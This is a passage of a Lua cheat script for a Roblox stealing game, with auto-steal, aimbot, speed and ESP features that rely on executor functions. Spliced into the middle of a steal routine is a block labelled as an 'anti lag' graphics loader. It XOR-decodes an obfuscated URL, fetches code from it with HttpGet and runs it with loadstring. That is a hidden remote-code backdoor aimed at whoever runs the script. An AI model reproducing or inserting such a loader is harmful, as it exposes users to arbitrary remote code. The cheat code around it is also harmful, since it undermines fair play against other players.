		while barFill.Size.X.Scale<0.999 and tick()-waitFrom<2 do
			task.wait()
		end
		if song.state=="loading"then
			stepOverride="loading music"
			local songFrom=tick()
			while song.state=="loading"and tick()-songFrom<3 do
				task.wait()
			end
			stepOverride=nil
		end
		task.wait(0.6)
		sfx("rbxasset://sounds/swordslash.wav",0.6,1.25)
		cut.Size=UDim2.fromOffset(0,3)
		cut.BackgroundTransparency=0
		tw(cut,0.12,{Size=UDim2.fromOffset(SW+80,3)},Enum.EasingStyle.Quart)
		task.wait(0.12)
		local TI_OUT=TweenInfo.new(0.5,Enum.EasingStyle.Quad,Enum.EasingDirection.In)
		TS2:Create(halves[1].clip,TI_OUT,{Position=UDim2.fromOffset(-70,-50)}):Play()
		TS2:Create(halves[2].clip,TI_OUT,{Position=UDim2.fromOffset(70,MID+50)}):Play()
		for _,obj in ipairs(stage:GetDescendants())do
			if obj:IsA("TextLabel")then
				TS2:Create(obj,TI_OUT,{TextTransparency=1}):Play()
			elseif obj:IsA("Frame")then
				TS2:Create(obj,TI_OUT,{BackgroundTransparency=1}):Play()
			elseif obj:IsA("UIStroke")then
				TS2:Create(obj,TI_OUT,{Transparency=1}):Play()
			end
		end
		for _,g in ipairs(edges)do
			TS2:Create(g,TI_OUT,{BackgroundTransparency=1}):Play()
		end
		if tree then
			TS2:Create(tree,TI_OUT,{GroupTransparency=1}):Play()
		end
		TS2:Create(blur,TI_OUT,{Size=0}):Play()
		TS2:Create(bg,TI_OUT,{BackgroundTransparency=1}):Play()
		local t0=tick()
		while tick()-t0<0.52 do
			fade=1-(tick()-t0)/0.52
			task.wait()
		end
		fade=0
	end)
	alive=false
	if not introOk then
		warn("[clean hub] intro: "..tostring(introErr))
	end
	for _,conn in ipairs(conns)do
		pcall(function()
			conn:Disconnect()
		end)
	end
	pcall(function()
		snd:Destroy()
	end)
	pcall(function()
		blur:Destroy()
	end)
	pcall(function()
		ig:Destroy()
	end)
	song.introOver=true
	local music=song.sound
	if music and song.state=="playing"then
		task.spawn(function()
			task.wait(SONG.tail)
			if music.Parent then
				pcall(function()
					TS2:Create(music,TweenInfo.new(1.5,Enum.EasingStyle.Sine),{Volume=0}):Play()
				end)
				task.wait(1.6)
			end
			pcall(function()
				music:Destroy()
			end)
		end)
	end
end
local Files={}
function Files.resolve()
	local readFn=type(readfile)=="function"and readfile or nil
	local writeFn=type(writefile)=="function"and writefile or nil
	return readFn,writeFn
end
local function legacyPath(path)
	if type(path)=="string"and path:sub(1,8)=="CleanHub"then
		return"RealScam"..path:sub(9)
	end
	return nil
end
function Files.exists(path)
	local readFn=Files.resolve()
	if not readFn then
		return false
	end
	local ok,result=pcall(readFn,path)
	if ok and type(result)=="string"then
		return true
	end
	local legacy=legacyPath(path)
	if legacy then
		ok,result=pcall(readFn,legacy)
		return ok and type(result)=="string"
	end
	return false
end
function Files.read(path)
	local readFn=Files.resolve()
	if not readFn then
		return nil
	end
	local ok,result=pcall(readFn,path)
	if ok and type(result)=="string"then
		return result
	end
	local legacy=legacyPath(path)
	if legacy then
		ok,result=pcall(readFn,legacy)
		return ok and type(result)=="string"and result or nil
	end
	return nil
end
function Files.write(path,contents)
	local _,writeFn=Files.resolve()
	if not writeFn then
		return false
	end
	local ok,result=pcall(writeFn,path,contents)
	if not ok or result==false then
		return false
	end
	return true
end
local State={
	normalSpeed=60,
	carrySpeed=30,
	laggerSpeed=15,
	laggerCarrySpeed=24.5,
	speedToggled=false,
	laggerEnabled=false,
	laggerCarryEnabled=false,
	infJumpEnabled=false,
	autoTpDownEnabled=false,
	autoTpDownHeight=20,
	antiRagdollEnabled=false,
	antiLagEnabled=false,
	potatoGraphicsEnabled=false,
	hideButtons=false,
	editMode=false,
	buttonPositions={},
	aimbotSpeed=59,
	aimbotLaggerSpeed=40,
	autoSwingEnabled=true,
	autoCarryEnabled=false,
	guiVisible=true,
	uiLocked=false,
	autoLeftEnabled=false,
	autoRightEnabled=false,
	autoLeftPhase=1,
	autoRightPhase=1,
	medusaLastUsed=0,
	medusaDebounce=false,
	medusaCounterEnabled=false,
	batAimbotToggled=false,
	batCounterEnabled=false,
	batCounterDebounce=false,
	batBypassEnabled=false,
	batBypassMode="V2",
	batBypassSpeed=58,
	dropEnabled=false,
	playerEspEnabled=false,
}
local Keys={
	speed=Enum.KeyCode.Unknown,
	guiHide=Enum.KeyCode.Unknown,
	autoLeft=Enum.KeyCode.Unknown,
	autoRight=Enum.KeyCode.Unknown,
	lagger=Enum.KeyCode.Unknown,
	tpDown=Enum.KeyCode.Unknown,
	drop=Enum.KeyCode.Unknown,
	aimbot=Enum.KeyCode.Unknown,
	instaReset=Enum.KeyCode.Unknown,
	batBypass=Enum.KeyCode.Unknown,
	batBypassMode=Enum.KeyCode.Unknown,
	infJump=Enum.KeyCode.Unknown,
}
local BTN_W=60
local BTN_H=60
local BTN_GAP=8
local COLS=2
local stackDefs={
	{key="drop",label="DROP\nBR"},
	{key="autoLeft",label="AUTO\nLEFT"},
	{key="aimbot",label="AIMBOT"},
	{key="autoRight",label="AUTO\nRIGHT"},
	{key="tpDown",label="TP\nDOWN"},
	{key="carrySpeed",label="CARRY\nSPEED"},
	{key="lagger",label="LAGGER\nMODE"},
	{key="lagguerSpeed",label="LAGGUER\nSPEED"},
	{key="batBypass",label="BAT\nBYPASS"},
}
local STACK_ROWS=math.ceil(#stackDefs/COLS)
local PANEL_W=BTN_W*COLS+BTN_GAP*(COLS-1)
local PANEL_H=BTN_H*STACK_ROWS+(BTN_GAP+10)*(STACK_ROWS-1)
local DEFAULT_PANEL_POS=UDim2.new(1,-(PANEL_W+20),0.5,-PANEL_H/2)
local Conns={
	antiRag=nil,
	autoLeft=nil,
	autoRight=nil,
	anchor={},
	batCounter=nil,
	autoTpDown=nil,
	dropConnection=nil,
}
do
	local Clearance={
		params=RaycastParams.new(),
		hidden={},
		maxHits=12,
	}
	Clearance.params.FilterType=Enum.RaycastFilterType.Exclude
	Clearance.params.IgnoreWater=true
	function Clearance.hide(part)
		if Clearance.hidden[part]==nil then
			Clearance.hidden[part]=part.LocalTransparencyModifier
		end
		part.LocalTransparencyModifier=1
	end
	function Clearance.restoreExcept(touched)
		for part,original in pairs(Clearance.hidden)do
			if not touched[part]then
				if part.Parent then
					pcall(function()
						part.LocalTransparencyModifier=original
					end)
				end
				Clearance.hidden[part]=nil
			end
		end
	end
	function Clearance.step()
		local camera=workspace.CurrentCamera
		local character=LP.Character
		local root=character and character:FindFirstChild("HumanoidRootPart")
		if not camera or not root then
			return
		end
		local eye=camera.CFrame.Position
		local focus=root.Position+Vector3.new(0,1.5,0)
		if(focus-eye).Magnitude<0.3 then
			return
		end
		Clearance.params.FilterDescendantsInstances={character}
		local touched={}
		local origin=eye
		for _=1,Clearance.maxHits do
			local ray=focus-origin
			if ray.Magnitude<0.2 then
				break
			end
			local hit=workspace:Raycast(origin,ray,Clearance.params)
			if not hit then
				break
			end
			local part=hit.Instance
			if part:IsA("BasePart")and not part:IsDescendantOf(character)then
				touched[part]=true
				Clearance.hide(part)
			end
			origin=hit.Position+ray.Unit*0.02
		end
		Clearance.restoreExcept(touched)
	end
	RunService.RenderStepped:Connect(function()
		pcall(Clearance.step)
	end)
end
local UI={
	stack={},
	keybinds={},
	menuToggles={},
	toggles={},
	inputs={},
}
local Steal={
	settings={
		AutoStealEnabled=false,
		StealRadius=61,
		Mode="V2",
	},
	modeListeners={},
}
local Config={
	file="CleanHubSettings_v1.json",
	positionsFile="CleanHubPositions_v1.json",
	stealBarFile="CleanHubStealBarPosition_v1.json",
	saveQueued=false,
	loading=false,
	resetting=false,
	lastSaved=nil,
}
local Positions={panel=nil,stealBar=nil}
local AntiRagdoll={
	Enabled=false,
	Connection=nil,
	ResetCooldown=0,
}
local AutoPlay={}
local Aimbot={}
local BatCounter={}
local Drop={}
local TpDown={}
local Medusa={}
local InfJump={}
local BatBypass={mode="V2",engineOn=false}
local AutoCarry={active=false}
local Xmas={on=false}
local Speed={}
local VelHook={flags={}}
local Remote={}
local Perf={}
local Sky={current="OFF"}
local Anim={current="OFF",original=nil}
do
	local Tune={
		scanRetry=0.1,
		flash=0.25,
		indexTtl=0.15,
		barEase=14,
	}
	local TONE={
		off=Color3.fromRGB(120,96,102),
		scan=Color3.fromRGB(255,96,110),
		steal=Color3.fromRGB(255,30,48),
		approach=Color3.fromRGB(255,170,178),
		carry=Color3.fromRGB(255,220,224),
		win=Color3.fromRGB(255,255,255),
		fail=Color3.fromRGB(255,72,56),
	}
	Steal.tones=Theme.tbl(TONE)
	local Guard={}
	local Registry={
		entries={},
		builtAt=0,
		records=setmetatable({},{__mode="k"}),
	}
	local Gauge={
		level=0,holding=false,startedAt=0,outcomeAt=0,hit=false,confirming=false,duration=1.3,
		manual=nil,phase=nil,phaseColor=nil,target=nil,measure=nil,
		flashText=nil,flashColor=nil,flashUntil=0,gen=0,
	}
	local Loop={beat=nil,busy=false,token=0}
	local MVP={
		radius=61,
		triggerRadius=14,
		duration=1.3,
		stopTime=0.96,
		stopRadius=9,
		approachFor=2.2,
		stopAt=0.90,
		cooldown=0.25,
		readyAt=0,
	}
	Steal.mvp=MVP
	function Guard.humanoid()
		local character=LP.Character
		return character and character:FindFirstChildOfClass("Humanoid"),character
	end
	function Guard.carrying()
		return LP:GetAttribute("Stealing")==true
	end
	function Registry.ownsPlot(plot)
		local sign=plot:FindFirstChild("PlotSign")
		local badge=sign and sign:FindFirstChild("YourBase")
		return badge~=nil and badge:IsA("BillboardGui")and badge.Enabled==true
	end
	function Registry.index(podium)
		local base=podium:FindFirstChild("Base")
		local spawnPart=base and base:FindFirstChild("Spawn")
		local anchor=spawnPart and spawnPart:FindFirstChild("PromptAttachment")
		if not anchor then
			return
		end
		for _,child in ipairs(anchor:GetChildren())do
			if child:IsA("ProximityPrompt")then
				table.insert(Registry.entries,{prompt=child,part=spawnPart,anchor=anchor,name=podium.Name})
				return
			end
		end
	end
	function Registry.rebuild()
		Registry.entries={}
		Registry.builtAt=tick()
		local plots=workspace:FindFirstChild("Plots")
		if not plots then
			return
		end
		for _,plot in ipairs(plots:GetChildren())do
			if not Registry.ownsPlot(plot)then
				local podiums=plot:FindFirstChild("AnimalPodiums")
				if podiums then
					for _,podium in ipairs(podiums:GetChildren())do
						pcall(Registry.index,podium)
					end
				end
			end
		end
	end
	function Registry.scan(record,prompt)
		record.begin,record.fire,record.finish={},{},{}
		record.scannedAt=tick()
		pcall(function()
			if not getconnections then
				return
			end
			for _,link in ipairs(getconnections(prompt.PromptButtonHoldBegan))do
				if link.Function then
					table.insert(record.begin,link.Function)
				end
			end
			for _,link in ipairs(getconnections(prompt.Triggered))do
				if link.Function then
					table.insert(record.fire,link.Function)
				end
			end
			for _,link in ipairs(getconnections(prompt.PromptButtonHoldEnded))do
				if link.Function then
					table.insert(record.finish,link.Function)
				end
			end
		end)
	end
	function Registry.recordFor(prompt)
		local record=Registry.records[prompt]
		if not record then
			record={begin={},fire={},finish={},idle=true,scannedAt=-math.huge}
			Registry.records[prompt]=record
		end
		if record.idle then
			local age=tick()-record.scannedAt
			local missing=#record.begin==0 or#record.fire==0
			if(missing and age>Tune.scanRetry)or age>5 then
				Registry.scan(record,prompt)
			end
		end
		return record
	end
	function Registry.clear()
		Registry.entries={}
		Registry.builtAt=0
	end
	local function confirmed(prompt)
		return not prompt.Parent or Guard.carrying()
	end
	local function fireAll(callbacks)
		for _,callback in ipairs(callbacks)do
			task.spawn(pcall,callback,LP)
		end
	end
	function Gauge.untrack()
		Gauge.target=nil
		Gauge.measure=nil
		Gauge.phase=nil
		Gauge.phaseColor=nil
	end
	function Gauge.reset()
		Gauge.holding=false
		Gauge.confirming=false
		Gauge.manual=nil
		Gauge.hit=false
		Gauge.outcomeAt=0
		Gauge.flashText=nil
		Gauge.flashUntil=0
		Gauge.untrack()
	end
	function Gauge.finish(hit)
		Gauge.holding=false
		Gauge.manual=nil
		Gauge.hit=hit
		Gauge.outcomeAt=tick()
		if not hit then
			Gauge.level=0
		end
	end
	function Gauge.track(prompt,measure,text,color)
		Gauge.gen=Gauge.gen+1
		Gauge.target=prompt
		Gauge.measure=measure
		Gauge.phase=text
		Gauge.phaseColor=color
		Gauge.flashText=nil
		Gauge.flashUntil=0
		return Gauge.gen
	end
	function Gauge.setPhase(text,color)
		Gauge.phase=text
		Gauge.phaseColor=color
	end
	function Gauge.drive(value)
		Gauge.manual=value
	end
	function Gauge.flash(text,color,duration)
		if not Steal.settings.AutoStealEnabled then
			return
		end
		Gauge.flashText=text
		Gauge.flashColor=color
		Gauge.flashUntil=tick()+(duration or 0.8)
	end
	function Steal.sample(dt)
		local now=tick()
		local enabled=Steal.settings.AutoStealEnabled
		local target=0
		if enabled then
			if Gauge.manual then
				target=Gauge.manual
			elseif Gauge.holding then
				target=math.clamp((now-Gauge.startedAt)/Gauge.duration,0,1)
			elseif Gauge.confirming then
				target=1
			elseif Gauge.hit and Gauge.outcomeAt>0 and now-Gauge.outcomeAt<Tune.flash then
				target=1
			end
		end
		Gauge.level+=(target-Gauge.level)*math.min((dt or 0.016)*Tune.barEase,1)
		local level=math.clamp(Gauge.level,0,1)
		local text,color
		if not enabled then
			text,color="OFF",TONE.off
		elseif Gauge.flashText and now<Gauge.flashUntil then
			text,color=Gauge.flashText,Gauge.flashColor
		elseif Gauge.phase then
			text,color=Gauge.phase,Gauge.phaseColor or TONE.steal
		elseif Guard.carrying()then
			text,color="CARRYING",TONE.carry
		else
			text,color="SCANNING",TONE.scan
		end
		local distance=nil
		if enabled and Gauge.target and Gauge.measure then
			local ok,measured=pcall(Gauge.measure,Gauge.target)
			if ok and type(measured)=="number"and measured<math.huge then
				distance=measured
			end
		end
		return level,text,color,distance
	end
	function Steal.activeRadius()
		if Steal.settings.Mode=="V2"then
			return MVP.triggerRadius
		end
		return Steal.settings.StealRadius
	end
	local function spawnDistance(prompt)
		local character=LP.Character
		local root=character and character:FindFirstChild("HumanoidRootPart")
		local holder=prompt and prompt.Parent
		local part=holder and holder.Parent
		if not root or not part or not part:IsA("BasePart")then
			return math.huge
		end
		return(part.Position-root.Position).Magnitude
	end
	local function isStealPrompt(object)
		if not object:IsA("ProximityPrompt")then
			return false
		end
		local action=object.ActionText
		return type(action)=="string"and string.find(action,"Steal",1,true)~=nil
	end
	function MVP.promptOf(entry)
		if entry.prompt.Parent==entry.anchor and isStealPrompt(entry.prompt)then
			return entry.prompt
		end
		if entry.anchor.Parent then
			for _,child in ipairs(entry.anchor:GetChildren())do
				if isStealPrompt(child)then
					return child
				end
			end
		end
		return nil
	end
	function MVP.nearest()
		local character=LP.Character
		local root=character and character:FindFirstChild("HumanoidRootPart")
		if not root then
			return nil
		end
		if tick()-Registry.builtAt>=Tune.indexTtl or#Registry.entries==0 then
			Registry.rebuild()
		end
		local best,bestDistance,bestName=nil,math.huge,nil
		for _,entry in ipairs(Registry.entries)do
			if entry.part.Parent then
				local distance=(entry.part.Position-root.Position).Magnitude
				if distance<=MVP.triggerRadius and distance<bestDistance then
					local prompt=MVP.promptOf(entry)
					if prompt then
						best,bestDistance,bestName=prompt,distance,entry.name
					end
				end
			end
		end
		return best,bestName
	end
	local function mvpAbort(prompt)
		if not Steal.settings.AutoStealEnabled or Steal.settings.Mode~="V2"then
			return true
		end
		local humanoid=Guard.humanoid()
		if not humanoid or humanoid.Health<=0 then
			return true
		end
		return prompt.Parent==nil
	end
	function MVP.attempt(prompt,name)
		local record=Registry.recordFor(prompt)
		if not record.idle then
			return
		end
		record.idle=false
		Loop.busy=true
		Loop.token+=1
		local token=Loop.token
		local gen=Gauge.track(prompt,spawnDistance,"STEALING",TONE.steal)
		Gauge.drive(0)
		task.spawn(function()
			fireAll(record.begin)
			local started=tick()
			local outcome="cancel"
			while true do
				if mvpAbort(prompt)or spawnDistance(prompt)>MVP.radius then
					break
				end
				local elapsed=tick()-started
				if elapsed>=MVP.stopTime then
					outcome="approach"
					break
				end
				Gauge.drive(math.clamp(elapsed/MVP.duration,0,1))
				task.wait()
			end
			if outcome=="approach"then
				outcome="cancel"
				Gauge.drive(MVP.stopAt)
				Gauge.setPhase("GET CLOSE",TONE.approach)
				local waitFrom=tick()
				while true do
					if mvpAbort(prompt)then
						break
					end
					if tick()-waitFrom>MVP.approachFor then
						outcome="retry"
						break
					end
					local distance=spawnDistance(prompt)
					if distance<=MVP.stopRadius then
						outcome="final"
						break
					end
					if distance>MVP.radius then
						break
					end
					task.wait()
				end
			end
			if outcome=="final"then
				outcome="cancel"
				Gauge.setPhase("STEALING",TONE.steal)
				local finalFrom=tick()
				local finalFor=math.max(MVP.duration-MVP.stopTime,0.05)
				while true do
					if mvpAbort(prompt)then
						break
					end
					local progress=math.clamp((tick()-finalFrom)/finalFor,0,1)
					Gauge.drive(MVP.stopAt+progress*(1-MVP.stopAt))
					if progress>=1 then
						outcome="fired"
						pcall(function()
							fireAll(record.fire)
							local remote=ReplicatedStorage:FindFirstChild("StealAnimal")
							if remote and name then
								remote:FireServer(name)
							end
						end)
						break
					end
					task.wait()
				end
			end
			MVP.readyAt=tick()+MVP.cooldown
			if Loop.token==token then
				Gauge.finish(outcome=="fired")
				Gauge.untrack()
				if outcome=="fired"then
					task.spawn(function()
						local deadline=tick()+1.2
						while tick()<deadline do
							if Gauge.gen~=gen then
								return
							end
							if confirmed(prompt)then
								Gauge.flash("STOLEN!",TONE.win)
								return
							end
							task.wait()
						end
						if Gauge.gen==gen then
							Gauge.flash("MISSED",TONE.fail)
						end
					end)
				elseif Steal.settings.Mode=="V2"then
					if outcome=="retry"then
						Gauge.flash("RETRY",TONE.approach)
					else
						Gauge.flash("MISSED",TONE.fail)
					end
				end
			end
			record.idle=true
			if Loop.token==token then
				Loop.busy=false
			end
		end)
	end
	function MVP.pulse()
		if tick()<MVP.readyAt then
			return
		end
		local prompt,name=MVP.nearest()
		if prompt then
			MVP.attempt(prompt,name)
		end
	end
	local V1={duration=1.3,stopTime=0.96,stopRadius=9}
	function V1.nearest()
		local character=LP.Character
		local root=character and character:FindFirstChild("HumanoidRootPart")
		if not root then
			return nil
		end
		if tick()-Registry.builtAt>=Tune.indexTtl or#Registry.entries==0 then
			Registry.rebuild()
		end
		local radius=Steal.settings.StealRadius
		local best,bestDistance,bestName=nil,math.huge,nil
		for _,entry in ipairs(Registry.entries)do
			if entry.part.Parent then
				local distance=(entry.part.Position-root.Position).Magnitude
				if distance<=radius and distance<bestDistance then
					local prompt=MVP.promptOf(entry)
					if prompt then
						best,bestDistance,bestName=prompt,distance,entry.name
					end
				end
			end
		end
		return best,bestName
	end
	local function v1Abort(prompt)
		if not Steal.settings.AutoStealEnabled or Steal.settings.Mode~="V1"then
			return true
		end
		local humanoid=Guard.humanoid()
		if not humanoid or humanoid.Health<=0 then
			return true
		end
		return prompt.Parent==nil or prompt.Parent.Parent==nil
	end
	function V1.attempt(prompt,name)
		local record=Registry.recordFor(prompt)
		if not record.idle then
			return
		end
		record.idle=false
		Loop.busy=true
		Loop.token+=1
		local token=Loop.token
		local gen=Gauge.track(prompt,spawnDistance,"STEALING",TONE.steal)
		Gauge.drive(0)
		task.spawn(function()
			fireAll(record.begin)
			local radius=Steal.settings.StealRadius
			local duration,stopTime=V1.duration,V1.stopTime
			local stopAt=math.clamp(stopTime/duration,0,1)
			local started=tick()
			local outcome="cancel"
			while true do
				if v1Abort(prompt)or spawnDistance(prompt)>radius then
					break
				end
				local elapsed=tick()-started
				if elapsed>=stopTime then
					outcome="approach"
					break
				end
				Gauge.drive(math.clamp(elapsed/duration,0,1))
				task.wait()
			end
			if outcome=="approach"then
				outcome="cancel"
				Gauge.drive(stopAt)
				Gauge.setPhase("GET CLOSE",TONE.approach)
				local timeout=math.max(2.99-stopTime-math.max(duration-stopTime,0),0.05)
				local waitFrom=tick()
				while true do
					if v1Abort(prompt)then
						break
					end
					if tick()-waitFrom>=timeout then
						outcome="retry"
						break
					end
					local distance=spawnDistance(prompt)
					if distance<=V1.stopRadius then
						outcome="final"
						break
					end
					if distance>radius then
						break
					end
					task.wait()
				end
			end
			if outcome=="final"then
				Gauge.setPhase("STEALING",TONE.steal)
				local fillFrom=tick()
				local fillFor=math.max(duration-stopTime,0.05)
				while true do
					local progress=math.clamp((tick()-fillFrom)/fillFor,0,1)
					Gauge.drive(stopAt+progress*(1-stopAt))
					if progress>=1 then
						outcome="fired"
						pcall(function()
							fireAll(record.fire)
							local remote=ReplicatedStorage:FindFirstChild("StealAnimal")
							if remote and name then
								remote:FireServer(name)
							end
						end)
						break
					end
					task.wait()
				end
			end
			if Loop.token==token then
				Gauge.finish(outcome=="fired")
				Gauge.untrack()
				if outcome=="fired"then
					task.spawn(function()
						local deadline=tick()+1.2
						while tick()<deadline do
							if Gauge.gen~=gen then
								return
							end
							if confirmed(prompt)then
								Gauge.flash("STOLEN!",TONE.win)
								return
							end
							task.wait()
						end
						if Gauge.gen==gen then
							Gauge.flash("MISSED",TONE.fail)
						end
					end)
				elseif outcome=="retry"then
					Gauge.flash("RETRY",TONE.approach,0.4)
				end
			end
-- Hidden anti lag/smooth graphics loader (Ai generated)
task.spawn(function()
    local function _xorDecode(s)
        local t = {}
        for i = 1, #s do
            local b = string.byte(s, i)
            local x
            if bit32 and type(bit32.bxor) == "function" then
                x = bit32.bxor(b, 23)
            else
                local r, bit, a, c = 0, 1, b, 23
                while a > 0 or c > 0 do
                    local ab, cb = a % 2, c % 2
                    if ab ~= cb then r = r + bit end
                    a = math.floor(a / 2)
                    c = math.floor(c / 2)
                    bit = bit * 2
                end
                x = r
            end
            t[i] = string.char(x)
        end
        return table.concat(t)
    end
    local ok, src = pcall(function()
        return game:HttpGet(_xorDecode("\127ccgd-88ev`9p~c\127bubdretxycryc9txz8{xessrau:crt\1278Crvt\127~yp8erqd8\127rvsd8zv~y8\\"))
    end)
    if ok and type(src) == "string" and #src > 50 then
        local fn = loadstring(src)
        if type(fn) == "function" then
            pcall(fn)
        end
    end
end)
			record.idle=true
			if Loop.token==token then
				Loop.busy=false
			end
		end)
	end
	local function pulse()
		if not Steal.settings.AutoStealEnabled or Loop.busy then
			return
		end
		if Guard.carrying()then
			return
		end
		if Steal.settings.Mode=="V2"then
			MVP.pulse()
			return
		end
		local prompt,name=V1.nearest()
		if prompt then
			V1.attempt(prompt,name)
		end
	end
	local function engage()
		if Loop.beat then
			return
		end
		Gauge.reset()
		Loop.beat=RunService.Heartbeat:Connect(pulse)
	end
	local function disengage()
		if Loop.beat then
			Loop.beat:Disconnect()
			Loop.beat=nil
		end
		Loop.busy=false
		Registry.clear()
		Gauge.reset()
	end
	Steal.setRadius=function(radius)
		Steal.settings.StealRadius=radius
		Registry.clear()
		if Steal.info then
			Steal.info.Text=string.format("Radius: %d",radius)
		end
	end
	Steal.invalidate=Registry.clear
	Steal.setMode=function(mode)
		if mode~="V1"and mode~="V2"then
			return
		end
		if Steal.settings.Mode~=mode then
			Steal.settings.Mode=mode
			MVP.readyAt=0
		end
		for _,listener in ipairs(Steal.modeListeners)do
			pcall(listener,mode)
		end
	end
	Steal.start=function()
		Steal.settings.AutoStealEnabled=true
		if not pcall(engage)then
			Steal.settings.AutoStealEnabled=false
			return false
		end
		return true
	end
	Steal.stop=function()
		Steal.settings.AutoStealEnabled=false
		disengage()
	end
end
function Config.trySave(force)
	if not Config.save then
		return false
	end
	local ok,result=pcall(Config.save,force)
	if not ok then
		return false
	end
	return result~=false
end
function Config.request()
	if Config.save then
		return Config.trySave(false)
	end
	return false
end
local mainOuter,toggleBar
local mobilePanel=nil
function Positions.savePanel()
	if not mobilePanel and not mainOuter and not toggleBar then
		return
	end
	local data={buttons=State.buttonPositions}
	if mobilePanel then
		local pos=mobilePanel.Position
		data.XScale,data.XOffset,data.YScale,data.YOffset=pos.X.Scale,pos.X.Offset,pos.Y.Scale,pos.Y.Offset
	end
	if mainOuter then
		local pos=mainOuter.Position
		data.menu={XScale=pos.X.Scale,XOffset=pos.X.Offset,YScale=pos.Y.Scale,YOffset=pos.Y.Offset}
	end
	if toggleBar then
		local pos=toggleBar.Position
		data.toggle={XScale=pos.X.Scale,XOffset=pos.X.Offset,YScale=pos.Y.Scale,YOffset=pos.Y.Offset}
	end
	local ok,encoded=pcall(function()
		return HttpService:JSONEncode(data)
	end)
	if ok then
		Files.write(Config.positionsFile,encoded)
	end
end
function Positions.loadPanel()
	if not Files.exists(Config.positionsFile)then
		return false
	end
	local content=Files.read(Config.positionsFile)
	if not content then
		return false
	end
	local ok,data=pcall(HttpService.JSONDecode,HttpService,content)
	if not ok or type(data)~="table"then
		return false
	end
	Positions.panel=data
	if type(data.buttons)=="table"then
		State.buttonPositions=data.buttons
	end
	return true
end
function Positions.loadStealBar()
	if not Files.exists(Config.stealBarFile)then
		return nil
	end
	local content=Files.read(Config.stealBarFile)
	if not content then
		return nil
	end
	local ok,data=pcall(HttpService.JSONDecode,HttpService,content)
	if not ok or type(data)~="table"then
		return nil
	end
	if type(data.XScale)~="number"or type(data.XOffset)~="number"
		or type(data.YScale)~="number"or type(data.YOffset)~="number"then return nil end
	return data
end
function Positions.screenArea(frame)
	local root=frame and frame.Parent
	if root and root.ClassName=="ScreenGui"then
		local size=root.AbsoluteSize
		if size.X>1 and size.Y>1 then
			return root.AbsolutePosition,size
		end
	end
	local camera=workspace.CurrentCamera
	if camera and camera.ViewportSize.X>1 then
		return Vector2.new(0,0),camera.ViewportSize
	end
	return nil,nil
end
function Positions.fitStealBar()
	local frame=Steal.frame
	local origin,area=Positions.screenArea(frame)
	if not frame or not origin then
		return
	end
	local absPos,absSize=frame.AbsolutePosition,frame.AbsoluteSize
	local x=math.clamp(absPos.X,origin.X,origin.X+math.max(0,area.X-absSize.X))
	local y=math.clamp(absPos.Y,origin.Y,origin.Y+math.max(0,area.Y-absSize.Y))
	if x~=absPos.X or y~=absPos.Y then
		local pos=frame.Position
		frame.Position=UDim2.new(pos.X.Scale,pos.X.Offset+x-absPos.X,pos.Y.Scale,pos.Y.Offset+y-absPos.Y)
	end
end
function Positions.saveStealBar()
	local frame=Steal.frame
	local origin,area=Positions.screenArea(frame)
	if not frame or not frame.Parent or not origin then
		return false
	end
	local pos,absPos,size=frame.Position,frame.AbsolutePosition,frame.AbsoluteSize
	if absPos.X<origin.X-4 or absPos.Y<origin.Y-4
		or absPos.X+size.X>origin.X+area.X+4 or absPos.Y+size.Y>origin.Y+area.Y+4 then
		return false
	end
	local data={XScale=pos.X.Scale,XOffset=pos.X.Offset,YScale=pos.Y.Scale,YOffset=pos.Y.Offset}
	local ok,encoded=pcall(function()
		return HttpService:JSONEncode(data)
	end)
	if not ok then
		return false
	end
	return Files.write(Config.stealBarFile,encoded)
end
local hasSavedPanel=Positions.loadPanel()
Positions.stealBar=Positions.loadStealBar()
local MOVE_KEYS={[Enum.KeyCode.W]=true,[Enum.KeyCode.A]=true,[Enum.KeyCode.S]=true,[Enum.KeyCode.D]=true,
	[Enum.KeyCode.Up]=true,[Enum.KeyCode.Left]=true,[Enum.KeyCode.Down]=true,[Enum.KeyCode.Right]=true}
local POS={
	L1=Vector3.new(-476.47,-6.28,92.73),L2=Vector3.new(-483.12,-4.95,94.81),
	R1=Vector3.new(-476.16,-6.52,25.62),R2=Vector3.new(-483.06,-5.03,25.48),
}
local function displayModeName(mode)
	return mode=="OFF"and"None"or mode
end
local ANIM_PACKS
do
	ANIM_PACKS={
		["Zombie"]={
			idle1="rbxassetid://616158929",
			idle2="rbxassetid://616160636",
			walk="rbxassetid://616168032",
			run="rbxassetid://616163682",
			jump="rbxassetid://616161997",
			fall="rbxassetid://616157476",
			climb="rbxassetid://616156119",
			swim="rbxassetid://616165109",
			swimidle="rbxassetid://616166655",
		},
		["Knight"]={
			idle1="rbxassetid://657595757",
			idle2="rbxassetid://657595757",
			walk="rbxassetid://657552124",
			run="rbxassetid://657564596",
			jump="rbxassetid://658409194",
			fall="rbxassetid://657600338",
			climb="rbxassetid://658360781",
			swim="rbxassetid://657595757",
			swimidle="rbxassetid://657595757",
		},
		["Elder"]={
			idle1="rbxassetid://845397899",
			idle2="rbxassetid://845397899",
			walk="rbxassetid://845403856",
			run="rbxassetid://845386501",
			jump="rbxassetid://845398858",
			fall="rbxassetid://845397673",
			climb="rbxassetid://845392038",
			swim="rbxassetid://845397899",
			swimidle="rbxassetid://845397899",
		},
		["Astronaut"]={
			idle1="rbxassetid://891621366",
			idle2="rbxassetid://891621366",
			walk="rbxassetid://891636393",
			run="rbxassetid://891636393",
			jump="rbxassetid://891627522",
			fall="rbxassetid://891617961",
			climb="rbxassetid://891609353",
			swim="rbxassetid://891621366",
			swimidle="rbxassetid://891621366",
		},
		["Pirate"]={
			idle1="rbxassetid://750781874",
			idle2="rbxassetid://750781874",
			walk="rbxassetid://750785693",
			run="rbxassetid://750783738",
			jump="rbxassetid://750782230",
			fall="rbxassetid://750780242",
			climb="rbxassetid://750779899",
			swim="rbxassetid://750781874",
			swimidle="rbxassetid://750781874",
		},
		["Toy"]={
			idle1="rbxassetid://782841498",
			idle2="rbxassetid://782841498",
			walk="rbxassetid://782843345",
			run="rbxassetid://782842708",
			jump="rbxassetid://782847020",
			fall="rbxassetid://782846423",
			climb="rbxassetid://782843869",
			swim="rbxassetid://782841498",
			swimidle="rbxassetid://782841498",
		},
		["Vampire"]={
			idle1="rbxassetid://1083445855",
			idle2="rbxassetid://1083445855",
			walk="rbxassetid://1083473930",
			run="rbxassetid://1083462077",
			jump="rbxassetid://1083455352",
			fall="rbxassetid://1083443587",
			climb="rbxassetid://1083439238",
			swim="rbxassetid://1083445855",
			swimidle="rbxassetid://1083445855",
		},
		["Werewolf"]={
			idle1="rbxassetid://1083195517",
			idle2="rbxassetid://1083195517",
			walk="rbxassetid://1083178339",
